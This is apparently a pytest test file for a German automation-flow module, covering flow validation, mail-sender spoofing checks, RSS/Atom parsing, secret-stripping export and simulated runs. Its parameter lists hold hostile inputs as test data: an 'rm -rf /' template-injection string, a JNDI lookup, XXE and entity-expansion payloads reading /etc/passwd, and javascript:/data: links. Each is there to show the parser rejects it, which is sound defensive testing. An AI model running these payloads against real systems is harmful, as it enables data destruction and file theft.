"""Phase 8A: flows in steps, mail filters, feeds, export and test runs, all without I/O."""

import copy
import json

import pytest

from myai import automation_flow as af
from myai.automation_flow import FeedError, FlowError


def flow(**changes):
    base = {
        'version': 1,
        'name': 'Rechnungen',
        'trigger': {'kind': 'mail', 'filter': {'sender_domain': 'bank.de'}},
        'steps': [
            {'id': 'mails', 'kind': 'source', 'place': 'mail'},
            {
                'id': 'wichtig',
                'kind': 'filter',
                'input': 'mails',
                'match': {
                    'any': [
                        {'subject_contains': 'Rechnung'},
                        {'compare': {'left': '{{item.unread}}', 'op': 'eq', 'right': True}},
                    ]
                },
            },
            {
                'id': 'gibt_es',
                'kind': 'branch',
                'if': {'compare': {'left': '{{steps.wichtig.output.count}}', 'op': 'gt', 'right': 0}},
                'then': ['melden'],
                'else': ['ruhe'],
            },
            {
                'id': 'liste',
                'kind': 'transform',
                'input': 'wichtig',
                'action': 'format',
                'template': '- {{item.subject}}',
            },
            {
                'id': 'melden',
                'kind': 'output',
                'target': 'notice',
                'title': 'Neu: {{steps.wichtig.output.count}}',
                'text': '{{steps.liste.output.text}}',
            },
            {'id': 'ruhe', 'kind': 'output', 'target': 'chat', 'text': 'Nichts Neues.'},
        ],
    }
    base.update(changes)
    return base


def step(flow_dict, step_id):
    return next(item for item in flow_dict['steps'] if item['id'] == step_id)


def refused(raw, words):
    with pytest.raises(FlowError) as caught:
        af.validate_flow(raw)
    assert words in str(caught.value)


# ---------------------------------------------------------------- Flow validation


def test_valid_flow_is_normalised_with_defaults():
    checked = af.validate_flow(flow())
    assert checked['state'] == 'draft' and checked['revision'] == 1
    assert checked['limits'] == {'max_items': 20, 'max_runs_per_day': 24, 'step_timeout_seconds': 120, 'max_chain': 1}
    assert step(checked, 'mails')['limit'] == 20
    assert af.plan_flow(flow()).order == ('mails', 'wichtig', 'gibt_es', 'liste', 'melden', 'ruhe')


def test_validation_does_not_change_the_input():
    raw = flow()
    before = copy.deepcopy(raw)
    af.validate_flow(raw)
    assert raw == before


@pytest.mark.parametrize(
    ('trigger', 'filled', 'words'),
    [
        ({'repeat': 'weekly', 'time': '08:00'}, {'weekday': 0}, 'jeden Montag um 08:00 Uhr'),
        ({'repeat': 'weekly', 'time': '08:00', 'weekday': 2}, {'weekday': 2}, 'jeden Mittwoch um 08:00 Uhr'),
        ({'repeat': 'monthly', 'time': '09:00'}, {'day': 1}, 'am 1. jeden Monats um 09:00 Uhr'),
        ({'repeat': 'monthly', 'time': '09:00', 'day': 15}, {'day': 15}, 'am 15. jeden Monats um 09:00 Uhr'),
    ],
)
def test_weekly_and_monthly_name_their_day(trigger, filled, words):
    checked = af.validate_flow(flow(trigger={'kind': 'schedule', **trigger}))['trigger']
    assert checked == {'kind': 'schedule', **trigger, **filled}
    assert af.describe_trigger(checked) == words


def test_order_follows_dependencies_not_list_position():
    raw = flow()
    raw['steps'] = [raw['steps'][4], *raw['steps'][:4], raw['steps'][5]]
    order = af.plan_flow(raw).order
    assert order.index('liste') < order.index('melden') and order.index('gibt_es') < order.index('melden')


@pytest.mark.parametrize(
    'change, words',
    [
        ({'version': 2}, 'Fassung'),
        ({'state': 'running'}, 'Zustand'),
        ({'extra': 1}, 'Unbekannte Angabe „extra“'),
        ({'steps': []}, 'mindestens einen Schritt'),
        ({'trigger': {'kind': 'webhook'}}, 'Auslöser „webhook“'),
        ({'trigger': {'kind': 'schedule', 'repeat': 'daily', 'time': '25:00'}}, 'Uhrzeit'),
        ({'trigger': {'kind': 'schedule', 'repeat': 'weekly', 'weekday': 7}}, '0 bis 6'),
        ({'trigger': {'kind': 'schedule', 'repeat': 'weekly', 'weekday': True}}, '0 bis 6'),
        ({'trigger': {'kind': 'schedule', 'repeat': 'monthly', 'day': 29}}, '1 bis 28'),
        ({'trigger': {'kind': 'schedule', 'repeat': 'daily', 'weekday': 0}}, 'nur bei „wöchentlich“'),
        ({'trigger': {'kind': 'schedule', 'repeat': 'weekly', 'day': 1}}, 'nur bei „monatlich“'),
        ({'trigger': {'kind': 'feed', 'url': 'javascript:alert(1)'}}, 'Webadresse'),
        ({'trigger': {'kind': 'feed', 'url': 'https://bank.de@evil.example/rss'}}, 'Webadresse'),
        ({'limits': {'max_items': 500}}, '1 bis 100'),
        ({'limits': {'max_chain': 4}}, '0 bis 3'),
        ({'limits': {'max_items': True}}, 'ganze Zahl'),
        ({'name': 'x' * 121}, 'zu lang'),
    ],
)
def test_invalid_flow_fields_are_refused(change, words):
    refused(flow(**change), words)


def test_unknown_step_kind_and_unknown_step_field_are_refused():
    raw = flow()
    raw['steps'].append({'id': 'code', 'kind': 'python', 'source': 'import os'})
    refused(raw, 'Schrittart „python“')
    raw = flow()
    step(raw, 'ruhe')['headers'] = {'X': '1'}
    refused(raw, 'Unbekannte Angabe „headers“ in Schritt „ruhe“')


@pytest.mark.parametrize('bad_id', ['Groß', '1a', 'a-b', 'a' * 33, '', None, ['x']])
def test_step_ids_are_strict(bad_id):
    raw = flow()
    raw['steps'][0]['id'] = bad_id
    refused(raw, 'Schrittname')


def test_duplicate_step_and_missing_output_are_refused():
    raw = flow()
    raw['steps'].append({'id': 'ruhe', 'kind': 'output', 'target': 'chat', 'text': 'x'})
    refused(raw, 'doppelt')
    raw = flow(steps=[{'id': 'mails', 'kind': 'source', 'place': 'mail'}])
    refused(raw, 'ausgibt')


def test_too_many_steps_are_refused():
    steps = [{'id': f's{index}', 'kind': 'output', 'target': 'chat', 'text': 'x'} for index in range(21)]
    refused(flow(steps=steps), 'höchstens 20 Schritte')
    assert af.validate_flow(flow(steps=steps[:20]))


def test_cycles_between_steps_are_refused():
    raw = flow(
        steps=[
            {'id': 'a', 'kind': 'output', 'target': 'chat', 'text': '{{steps.b.output.text}}'},
            {'id': 'b', 'kind': 'output', 'target': 'chat', 'text': '{{steps.a.output.text}}'},
        ]
    )
    refused(raw, 'im Kreis')
    raw = flow(
        steps=[
            {'id': 'a', 'kind': 'output', 'target': 'chat', 'text': 'x', 'needs': ['c']},
            {'id': 'b', 'kind': 'output', 'target': 'chat', 'text': 'x', 'needs': ['a']},
            {'id': 'c', 'kind': 'output', 'target': 'chat', 'text': 'x', 'needs': ['b']},
        ]
    )
    refused(raw, '„a“, „b“, „c“')


def test_a_branch_gating_what_it_depends_on_is_a_cycle():
    raw = flow()
    step(raw, 'gibt_es')['then'] = ['wichtig', 'melden']
    refused(raw, 'im Kreis')


def test_self_and_unknown_references_are_refused():
    raw = flow()
    step(raw, 'ruhe')['text'] = '{{steps.ruhe.output.text}}'
    refused(raw, 'sich selbst')
    raw = flow()
    step(raw, 'ruhe')['text'] = '{{steps.fehlt.output.text}}'
    refused(raw, 'unbekannten Schritt „fehlt“')
    raw = flow()
    step(raw, 'liste')['input'] = 'melden'
    refused(raw, 'Einträgen')


def test_item_references_only_in_filters_and_templates():
    raw = flow()
    step(raw, 'ruhe')['text'] = '{{item.subject}}'
    refused(raw, '{{item…}}')


def branch_chain(levels):
    steps, previous = [], None
    for level in range(levels):
        branch_id = f'b{level}'
        steps.append(
            {
                'id': branch_id,
                'kind': 'branch',
                'if': {'compare': {'left': '{{trigger.n}}', 'op': 'ge', 'right': level}},
                'then': [f'b{level + 1}' if level + 1 < levels else 'out'],
            }
        )
        previous = branch_id
    assert previous
    steps.append({'id': 'out', 'kind': 'output', 'target': 'chat', 'text': 'tief'})
    return flow(trigger={'kind': 'manual'}, steps=steps)


def test_branch_depth_is_capped_at_three():
    assert af.plan_flow(branch_chain(3)).depth == {'b0': 1, 'b1': 2, 'b2': 3}
    refused(branch_chain(4), 'höchstens 3 Ebenen')


def test_a_step_belongs_to_one_branch_only():
    raw = branch_chain(2)
    raw['steps'][0]['else'] = ['out']
    refused(raw, 'mehr als einer Verzweigung')
    raw = flow()
    step(raw, 'gibt_es')['else'] = ['melden']
    refused(raw, '„Dann“ und „Sonst“')


def test_branches_compare_only_and_need_an_arm():
    raw = flow()
    step(raw, 'gibt_es')['if'] = {'sender_domain': 'bank.de'}
    refused(raw, 'nur Vergleiche')
    raw = flow()
    step(raw, 'gibt_es')['then'] = []
    step(raw, 'gibt_es')['else'] = []
    refused(raw, '„Dann“ oder „Sonst“')


@pytest.mark.parametrize(
    'text',
    [
        "{{__import__('os').system('rm -rf /')}}",
        '{{ steps.mails.output.__class__ }}',
        '{{7*7}}',
        '${jndi:ldap://evil}',
        '{0.__class__.__mro__}',
        '{% for x in y %}',
        '{{steps..output}} {{ trigger.a b }}',
    ],
)
def test_code_like_text_stays_inert_literal_text(text):
    raw = flow(trigger={'kind': 'manual'}, steps=[{'id': 'out', 'kind': 'output', 'target': 'chat', 'text': text}])
    assert af.validate_flow(raw)['steps'][0]['text'] == text
    rendered = af.simulate_flow(raw)[0]['output']['text']
    assert rendered == text
    assert '49' not in rendered


def test_references_resolve_only_through_dicts_and_lists():
    context = {'trigger': {'a': {'b': [10, {'c': 'tief'}]}}, 'steps': {'s': {'count': 3}}}
    assert af.resolve('trigger.a.b.1.c', context) == 'tief'
    assert af.resolve('trigger.a.b.9', context) is None
    assert af.resolve('steps.s.output.count', context) == 3
    assert af.resolve('trigger.a.keys', context) is None
    assert af.resolve('trigger.__class__', context) is None
    rendered = af.render_template('{{trigger.x}}', {'trigger': {'x': '{{trigger.y}}', 'y': 'geheim'}})
    assert rendered == '{{trigger.y}}'  # values are never read a second time
    assert af.render_template('{{trigger.ok}} {{trigger.no}}', {'trigger': {'ok': True}}) == 'ja '


def test_chains_of_automations_are_limited():
    after = {'kind': 'automation_finished'}
    flows = {
        'a': flow(trigger={'kind': 'manual'}),
        'b': flow(trigger={**after, 'automation': 'a'}),
        'c': flow(trigger={**after, 'automation': 'b'}),
        'd': flow(trigger={**after, 'automation': 'c'}),
    }
    af.check_chains(flows)
    with pytest.raises(FlowError, match='Höchstens 3'):
        af.check_chains({**flows, 'e': flow(trigger={**after, 'automation': 'd'})})
    with pytest.raises(FlowError, match='im Kreis'):
        af.check_chains({**flows, 'a': flow(trigger={**after, 'automation': 'd'})})
    with pytest.raises(FlowError, match='im Kreis'):
        af.check_chains({'x': flow(trigger={**after, 'automation': 'x'})})
    assert af.may_continue_chain(1, {'max_chain': 1})
    assert not af.may_continue_chain(2, {'max_chain': 1})
    assert not af.may_continue_chain(4, {'max_chain': 99})
    assert not af.may_continue_chain(True, {'max_chain': 3})


# ---------------------------------------------------------------- Mail filter


MAIL = {
    'sender': 'Meine Bank <service@bank.de>',
    'subject': 'Ihre Rechnung Dezember',
    'body': 'Bitte zahlen Sie bis Freitag.',
    'attachments': ['rechnung.pdf'],
    'unread': True,
    'folder': 'INBOX',
}


def test_exact_sender_ignores_display_name_and_case():
    assert af.match_mail({'sender_equals': 'Service@Bank.de'}, MAIL)
    assert af.match_mail({'sender_equals': 'Bank <service@bank.de>'}, MAIL)
    assert not af.match_mail({'sender_equals': 'service@bank.de'}, {**MAIL, 'sender': 'other@bank.de'})


@pytest.mark.parametrize(
    'spoof',
    [
        '"service@bank.de" <boese@evil.example>',
        'service@bank.de <boese@evil.example>',
        'boese@evil.example (service@bank.de)',
        'service@bank.de.evil.example',
        'xservice@bank.de',
        'service@bank.de, boese@evil.example',
        'service@bank.de\n<boese@evil.example>',
        '',
    ],
)
def test_spoofed_senders_do_not_match(spoof):
    mail = {**MAIL, 'sender': spoof}
    assert not af.match_mail({'sender_equals': 'service@bank.de'}, mail)


@pytest.mark.parametrize(
    'sender, matches',
    [
        ('a@bank.de', True),
        ('a@mail.bank.de', True),
        ('a@BANK.DE', True),
        ('a@evilbank.de', False),
        ('a@bank.de.evil.example', False),
        ('"a@bank.de" <x@evil.example>', False),
        ('bank.de <x@evil.example>', False),
    ],
)
def test_sender_domain_matches_domain_and_subdomains_only(sender, matches):
    assert af.match_mail({'sender_domain': '@Bank.de'}, {**MAIL, 'sender': sender}) is matches


def test_and_or_not_trees():
    rule = {
        'all': [
            {'any': [{'sender_domain': 'bank.de'}, {'sender_domain': 'sparkasse.de'}]},
            {'subject_contains': 'rechnung'},
            {'not': {'folder_equals': 'Spam'}},
            {'has_attachment': True},
            {'unread': True},
        ]
    }
    assert af.match_mail(rule, MAIL)
    assert not af.match_mail(rule, {**MAIL, 'folder': 'spam'})
    assert not af.match_mail(rule, {**MAIL, 'attachments': []})
    assert not af.match_mail(rule, {**MAIL, 'unread': False})
    assert not af.match_mail(rule, {**MAIL, 'sender': 'a@post.de'})
    assert af.match_mail({'body_contains': 'FREITAG'}, MAIL)
    assert af.match_mail({'has_attachment': False}, {**MAIL, 'attachments': None})
    assert af.match_mail({'has_attachment': True}, {**MAIL, 'attachments': [], 'has_attachment': True})
    assert not af.match_mail({'subject_contains': 'x'}, 'keine Mail')


def nested(levels):
    rule = {'subject_contains': 'x'}
    for _ in range(levels - 1):
        rule = {'not': rule}
    return rule


def test_filter_depth_and_size_are_capped():
    assert af.match_mail(nested(4), {'subject': 'y'}) is True  # three times „nicht“
    with pytest.raises(FlowError, match='höchstens 4 Ebenen'):
        af.match_mail(nested(5), MAIL)
    many = {'any': [{'subject_contains': str(index)} for index in range(29)]}
    af.match_mail(many, MAIL)
    with pytest.raises(FlowError, match='höchstens 30'):
        af.match_mail({'any': [{'subject_contains': str(index)} for index in range(30)]}, MAIL)


@pytest.mark.parametrize(
    'rule, words',
    [
        ({'all': []}, 'mindestens eine'),
        ({'sender_equals': 'keine adresse'}, 'keine Mailadresse'),
        ({'sender_equals': 'a@b.de, c@d.de'}, 'keine Mailadresse'),
        ({'sender_domain': 'bank'}, 'keine Domain'),
        ({'unread': 'ja'}, 'ja oder nein'),
        ({'subject_contains': ''}, 'leer'),
        ({'subject_contains': 'x' * 501}, 'zu lang'),
        ({'regex': '.*'}, 'Unbekannte Bedingung'),
        ({'subject_contains': 'a', 'unread': True}, 'genau eine'),
        ({'compare': {'left': '{{item.x}}', 'op': 'eq', 'right': 1}}, 'nur Mail-Bedingungen'),
    ],
)
def test_broken_mail_filters_are_refused(rule, words):
    with pytest.raises(FlowError, match=words):
        af.match_mail(rule, MAIL)


def test_typed_comparisons():
    def holds(left, op, right=None):
        leaf = {'left': '{{trigger.v}}', 'op': op}
        if op not in ('empty', 'not_empty'):
            leaf['right'] = right
        rule = af.check_condition({'compare': leaf}, mail=False)
        return af.condition_holds(rule, None, {'trigger': {'v': left}})

    assert holds(3, 'gt', 2) and holds(3, 'ge', 3) and holds(2.5, 'lt', 3) and holds(3, 'le', 3)
    assert not holds('3', 'gt', 2)  # no silent conversion between text and number
    assert not holds(True, 'eq', 1) and not holds(1, 'eq', True)
    assert holds('Rechnung', 'eq', 'rechnung') and holds('b', 'gt', 'A')
    assert holds('Ihre Rechnung', 'contains', 'RECHNUNG') and holds(['a', 'b'], 'contains', 'B')
    assert holds(None, 'empty') and holds([], 'empty') and holds('x', 'not_empty')
    assert holds(1, 'ne', 2) and not holds(None, 'gt', 0)
    with pytest.raises(FlowError, match='Verweis'):
        af.check_condition({'compare': {'left': 'trigger.v', 'op': 'eq', 'right': 1}})
    with pytest.raises(FlowError, match='keine gültige Zahl'):
        af.check_condition({'compare': {'left': '{{trigger.v}}', 'op': 'eq', 'right': float('nan')}})
    with pytest.raises(FlowError, match='Unbekannte Angabe „right“'):
        af.check_condition({'compare': {'left': '{{trigger.v}}', 'op': 'empty', 'right': 1}})


# ---------------------------------------------------------------- Feeds


RSS = """<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0" xmlns:content="http://purl.org/rss/1.0/modules/content/">
  <channel>
    <title>Neues aus &amp; um MyAI</title>
    <image><title>Logo</title></image>
    <item>
      <title><![CDATA[Version <b>2</b> ist da]]></title>
      <link>https://example.org/v2</link>
      <guid isPermaLink="false">post-2</guid>
      <pubDate>Mon, 21 Dec 2026 10:00:00 +0100</pubDate>
      <description>&lt;p&gt;Viel &lt;b&gt;Neues&lt;/b&gt;&lt;script&gt;alert(1)&lt;/script&gt;&amp;nbsp;hier&lt;/p&gt;</description>
    </item>
    <item>
      <title>Gefährlicher Link</title>
      <link> java&#x09;script:alert(document.cookie)</link>
      <content:encoded>&lt;style&gt;p{}&lt;/style&gt;Inhalt</content:encoded>
    </item>
    <item><title>Doppelt</title><guid>post-2</guid></item>
    <item><title>Daten</title><link>data:text/html;base64,PHNjcmlwdD4=</link></item>
    <item><title>Datei</title><link>file:///etc/passwd</link></item>
  </channel>
</rss>""".encode()

ATOM = b"""<?xml version="1.0" encoding="utf-8"?>
<feed xmlns="http://www.w3.org/2005/Atom">
  <title type="text">Atom-Beispiel</title>
  <entry>
    <title type="html">Erster &lt;i&gt;Eintrag&lt;/i&gt;</title>
    <link rel="enclosure" href="https://example.org/a.mp3"/>
    <link href="https://example.org/1"/>
    <id>urn:uuid:1</id>
    <updated>2026-12-20T08:00:00Z</updated>
    <published>2026-12-19T08:00:00+01:00</published>
    <author><name>Nicht der Titel</name></author>
    <source><title>Auch nicht</title></source>
    <summary type="xhtml"><div xmlns="http://www.w3.org/1999/xhtml">Kurz <b>gesagt</b></div></summary>
  </entry>
  <entry>
    <title>Relativ</title>
    <link rel="alternate" href="/2"/>
  </entry>
</feed>"""


def test_rss_is_read_and_normalised():
    feed = af.parse_feed(RSS)
    assert feed['kind'] == 'rss' and feed['title'] == 'Neues aus & um MyAI'
    first, second, *rest = feed['entries']
    assert first['title'] == 'Version 2 ist da'
    assert first['link'] == 'https://example.org/v2'
    assert first['id'] == 'post-2'
    assert first['published'] == '2026-12-21T09:00:00Z'
    assert first['summary'] == 'Viel Neues hier'
    assert second['link'] == '' and second['summary'] == 'Inhalt'
    assert [entry['title'] for entry in rest] == ['Daten', 'Datei']
    assert all(entry['link'] == '' for entry in rest)
    assert len({entry['entry_key'] for entry in feed['entries']}) == 4  # the repeated guid counts once


def test_atom_is_read_and_normalised():
    feed = af.parse_feed(ATOM, base_url='https://example.org/feed')
    assert feed['kind'] == 'atom' and feed['title'] == 'Atom-Beispiel'
    first, second = feed['entries']
    assert first == {
        'id': 'urn:uuid:1',
        'title': 'Erster Eintrag',
        'link': 'https://example.org/1',
        'published': '2026-12-19T07:00:00Z',
        'summary': 'Kurz gesagt',
        'entry_key': af.entry_key(first),
    }
    assert second['link'] == 'https://example.org/2'
    assert af.parse_feed(ATOM)['entries'][1]['link'] == ''  # no base, no relative link


def test_entry_keys_are_stable_and_find_new_entries():
    before = af.parse_feed(RSS)['entries']
    again = af.parse_feed(RSS)['entries']
    assert [entry['entry_key'] for entry in before] == [entry['entry_key'] for entry in again]
    seen = [entry['entry_key'] for entry in before[:2]]
    assert af.new_entries(again, seen) == again[2:]
    assert af.entry_key({'title': 'a', 'published': ''}) != af.entry_key({'title': 'b', 'published': ''})


@pytest.mark.parametrize(
    'xml',
    [
        b'<?xml version="1.0"?><!DOCTYPE rss [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        b'<rss><channel><item><title>&xxe;</title></item></channel></rss>',
        b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;">]>'
        b'<rss><channel><title>&lol2;</title></channel></rss>',
        b'<!DOCTYPE rss SYSTEM "http://evil.example/rss.dtd"><rss/>',
        b'<!DOCTYPE rss><rss/>',
    ],
)
def test_document_types_and_entities_are_refused(xml):
    with pytest.raises(FeedError, match='Dokumenttyp'):
        af.parse_feed(xml)


@pytest.mark.parametrize(
    'xml, words',
    [
        (b'', 'leer'),
        (b'<rss><channel>', 'kein gültiges XML'),
        (b'<rss><channel><title>&nbsp;</title></channel></rss>', 'kein gültiges XML'),
        (b'<html><body>Hallo</body></html>', 'kein RSS- oder Atom-Feed'),
        (b'<rss>' + b'x' * af.MAX_FEED_BYTES + b'</rss>', 'zu groß'),
        (b'<rss>' + b'<a>' * 70 + b'</a>' * 70 + b'</rss>', 'zu tief'),
    ],
)
def test_broken_feeds_are_refused(xml, words):
    with pytest.raises(FeedError, match=words):
        af.parse_feed(xml)


def test_feed_items_and_texts_are_capped():
    items = b''.join(b'<item><title>T%d</title><guid>%d</guid></item>' % (index, index) for index in range(150))
    feed = af.parse_feed(b'<rss><channel>' + items + b'</channel></rss>')
    assert len(feed['entries']) == af.MAX_FEED_ITEMS
    long = b'<rss><channel><item><title>' + b'a' * 5000 + b'</title><description>' + b'b ' * 5000
    feed = af.parse_feed(long + b'</description></item></channel></rss>')
    assert len(feed['entries'][0]['title']) == 300 and feed['entries'][0]['title'].endswith('…')
    assert len(feed['entries'][0]['summary']) <= 1000


@pytest.mark.parametrize(
    'raw',
    [
        'javascript:alert(1)',
        ' JaVaScRiPt:alert(1)',
        'java\nscript:alert(1)',
        'data:text/html,x',
        'file:///etc/passwd',
        'vbscript:x',
        'https://bank.de@evil.example/',
        '//evil.example/x',
        'https://',
    ],
)
def test_unsafe_links_are_dropped(raw):
    assert af.safe_link(raw) == ''


def test_relative_links_need_a_web_base():
    assert af.safe_link('/x', 'https://example.org/feed') == 'https://example.org/x'
    assert af.safe_link('/x', 'file:///feed') == ''
    assert af.safe_link('javascript:alert(1)', 'https://example.org/') == ''


# ---------------------------------------------------------------- Export and import


def test_export_strips_owner_device_and_secrets():
    raw = flow(state='active', revision=7, owner='lars', account_id=3, id='a1', created_at='heute')
    raw['trigger'] = {'kind': 'feed', 'url': 'https://user:pw@example.org/rss?token=abc123', 'api_key': 'sk-x'}
    step(raw, 'ruhe')['password'] = 'hunter2'
    step(raw, 'ruhe')['text'] = 'Zugang: password=hunter2 und Bearer abcdefghijklmnop1234'
    text = af.export_flow(raw)
    for secret in ('lars', 'account_id', 'a1', 'heute', 'hunter2', 'abc123', 'user:pw', 'sk-x', 'abcdefghijklmnop1234'):
        assert secret not in text
    data = json.loads(text)
    assert set(data) == set(af.FLOW_KEYS)
    assert data['state'] == 'active' and data['revision'] == 7
    assert data['trigger']['url'].startswith('https://example.org/rss?token=')


def test_export_and_import_round_trip_lands_as_draft():
    raw = flow(state='active', revision=9)
    back = af.import_flow(af.export_flow(raw))
    assert back['state'] == 'draft' and back['revision'] == 1
    expected = af.validate_flow(raw)
    assert {**back, 'state': 'active', 'revision': 9} == expected
    assert af.import_flow(af.export_flow(raw).encode('utf-8')) == back


@pytest.mark.parametrize(
    'change, words',
    [
        ({'owner': 'lars'}, 'Zugangsdaten („owner“)'),
        ({'token': 'x'}, 'Zugangsdaten („token“)'),
        ({'name': 'Mein api_key: sk-abcdefghijklmnop123456'}, 'Zugangsdaten'),
        ({'trigger': {'kind': 'manual', 'headers': {'Authorization': 'x'}}}, 'Zugangsdaten („headers“)'),
        ({'trigger': {'kind': 'manual', 'smtp_password': 'x'}}, 'Zugangsdaten („smtp_password“)'),
        ({'favourite': 1}, 'Unbekannte Angabe „favourite“'),
    ],
)
def test_import_refuses_secrets_and_unknown_keys(change, words):
    raw = flow(**change)
    with pytest.raises(FlowError) as caught:
        af.import_flow(json.dumps(raw))
    assert words in str(caught.value)


def test_import_refuses_nested_secrets_and_unknown_step_keys():
    raw = flow()
    step(raw, 'mails')['cookie'] = 'a=b'
    with pytest.raises(FlowError, match='cookie'):
        af.import_flow(json.dumps(raw))
    raw = flow()
    step(raw, 'mails')['run'] = 'sofort'
    with pytest.raises(FlowError, match='Unbekannte Angabe „run“'):
        af.import_flow(json.dumps(raw))


@pytest.mark.parametrize(
    'raw, words',
    [
        ('', 'leer'),
        ('{', 'kein gültiger Ablauf'),
        ('[]', 'kein gültiger Ablauf'),
        ('{"version": 1, "version": 1}', 'doppelt'),
        ('{"version": NaN}', 'keine gültige Zahl'),
        (b'\xff\xfe', 'kein gültiger Ablauf'),
        ('[' * 100_000, 'zu groß'),
        ('[' * 30_000 + ']' * 30_000, 'kein gültiger Ablauf'),
    ],
)
def test_import_parses_strictly(raw, words):
    with pytest.raises(FlowError, match=words):
        af.import_flow(raw)


def test_import_checks_the_whole_flow():
    raw = flow()
    step(raw, 'ruhe')['needs'] = ['ruhe']
    with pytest.raises(FlowError, match='sich selbst'):
        af.import_flow(json.dumps(raw))
    raw = flow(trigger={'kind': 'mail', 'filter': nested(5)})
    with pytest.raises(FlowError, match='Ebenen'):
        af.import_flow(json.dumps(raw))


# ---------------------------------------------------------------- Differences between versions


def test_diff_names_every_change_in_german():
    old = flow(state='active', revision=3)
    new = flow(name='Rechnungen der Bank', limits={'max_items': 50})
    new['trigger'] = {'kind': 'schedule', 'repeat': 'daily', 'time': '07:30'}
    step(new, 'ruhe')['text'] = 'Heute nichts.'
    new['steps'] = [item for item in new['steps'] if item['id'] != 'liste']
    step(new, 'melden')['text'] = '{{steps.wichtig.output.count}} neue Mails'
    new['steps'].append({'id': 'notiz', 'kind': 'output', 'target': 'document', 'text': 'x'})
    assert af.diff_flows(old, new) == [
        'Name: „Rechnungen“ → „Rechnungen der Bank“',
        'Auslöser: neue Mail mit Filter → täglich um 07:30 Uhr',
        'Schritt „melden“: Text geändert',
        'Schritt „ruhe“: Text geändert',
        'Schritt „notiz“ (Ausgeben) hinzugefügt',
        'Schritt „liste“ (Umformen) entfernt',
        'Höchstens Einträge je Lauf: 20 → 50',
    ]


def test_diff_of_same_flow_is_empty_and_order_and_filter_count():
    assert af.diff_flows(flow(state='active', revision=2), flow()) == []
    moved = flow()
    moved['steps'] = [moved['steps'][5], *moved['steps'][:5]]
    assert af.diff_flows(flow(), moved) == ['Reihenfolge der Schritte geändert']
    other = flow(trigger={'kind': 'mail', 'filter': {'sender_domain': 'post.de'}})
    assert af.diff_flows(flow(), other) == ['Auslöser: Filter geändert']


# ---------------------------------------------------------------- Test runs


SAMPLES = {
    'trigger': {'sender': 'service@bank.de'},
    'steps': {
        'mails': [
            {'subject': 'Rechnung 12', 'sender': 'service@bank.de'},
            {'subject': 'Termin', 'unread': True},
            {'subject': 'Werbung {{trigger.sender}}', 'unread': False},
        ]
    },
}


def test_simulation_runs_filters_branches_and_templates():
    trace = af.simulate_flow(flow(), SAMPLES)
    by_id = {entry['id']: entry for entry in trace}
    assert [entry['id'] for entry in trace] == ['mails', 'wichtig', 'gibt_es', 'liste', 'melden', 'ruhe']
    assert by_id['mails']['input'] == 'Testdaten: 3 Einträge'
    assert by_id['wichtig']['output']['count'] == 2 and by_id['wichtig']['note'] == '2 von 3 passen.'
    assert by_id['gibt_es']['decision'] is True
    assert by_id['melden']['output'] == {'target': 'notice', 'title': 'Neu: 2', 'text': '- Rechnung 12\n- Termin'}
    assert by_id['ruhe']['status'] == 'skipped' and 'Anderer Zweig' in by_id['ruhe']['note']


def test_simulation_takes_the_else_arm_and_skips_dependants():
    samples = {'steps': {'mails': [{'subject': 'Werbung'}]}}
    by_id = {entry['id']: entry for entry in af.simulate_flow(flow(), samples)}
    assert by_id['gibt_es']['decision'] is False
    assert by_id['melden']['status'] == 'skipped'
    assert by_id['ruhe']['status'] == 'ran' and by_id['ruhe']['output']['text'] == 'Nichts Neues.'
    raw = flow()
    raw['steps'].append({'id': 'danach', 'kind': 'output', 'target': 'chat', 'text': '{{steps.melden.output.text}}'})
    by_id = {entry['id']: entry for entry in af.simulate_flow(raw, samples)}
    assert by_id['danach']['status'] == 'skipped' and '„melden“' in by_id['danach']['note']


def test_nested_branch_skip_propagates():
    raw = branch_chain(3)
    by_id = {entry['id']: entry for entry in af.simulate_flow(raw, {'trigger': {'n': 1}})}
    assert by_id['b0']['decision'] is True and by_id['b1']['decision'] is True and by_id['b2']['decision'] is False
    assert by_id['out']['status'] == 'skipped'
    by_id = {entry['id']: entry for entry in af.simulate_flow(raw, {'trigger': {'n': -1}})}
    assert by_id['b1']['status'] == 'skipped' and 'lief nicht' in by_id['b2']['note']


def test_simulation_without_samples_extract_and_summarize():
    raw = flow(
        trigger={'kind': 'manual'},
        limits={'max_items': 2},
        steps=[
            {'id': 'feed', 'kind': 'source', 'place': 'feed', 'url': 'https://example.org/rss'},
            {'id': 'felder', 'kind': 'transform', 'input': 'feed', 'action': 'extract', 'fields': ['title', 'link']},
            {'id': 'kurz', 'kind': 'transform', 'input': 'feed', 'action': 'summarize', 'instruction': 'Kurz.'},
            {'id': 'out', 'kind': 'output', 'target': 'document', 'text': '{{steps.kurz.output.text}}'},
        ],
    )
    trace = af.simulate_flow(raw)
    assert trace[0]['input'] == 'Keine Testdaten' and trace[0]['output'] == {'items': [], 'count': 0}
    assert 'KI' in trace[2]['note']
    entries = [{'title': f'T{index}', 'link': 'https://x.org', 'extra': 'weg'} for index in range(5)]
    trace = af.simulate_flow(raw, {'steps': {'feed': {'items': entries}, 'kurz': 'Drei Neuigkeiten.'}})
    assert trace[0]['output']['count'] == 2  # limits.max_items
    assert trace[1]['output']['items'] == [
        {'title': 'T0', 'link': 'https://x.org'},
        {'title': 'T1', 'link': 'https://x.org'},
    ]
    assert trace[3]['output']['text'] == 'Drei Neuigkeiten.'


def test_simulation_refuses_bad_samples_and_bad_flows():
    with pytest.raises(FlowError, match='Unbekannte Angabe „mailbox“'):
        af.simulate_flow(flow(), {'mailbox': []})
    with pytest.raises(FlowError, match='Zuordnungen'):
        af.simulate_flow(flow(), {'steps': []})
    with pytest.raises(FlowError):
        af.simulate_flow(flow(steps=[]), SAMPLES)
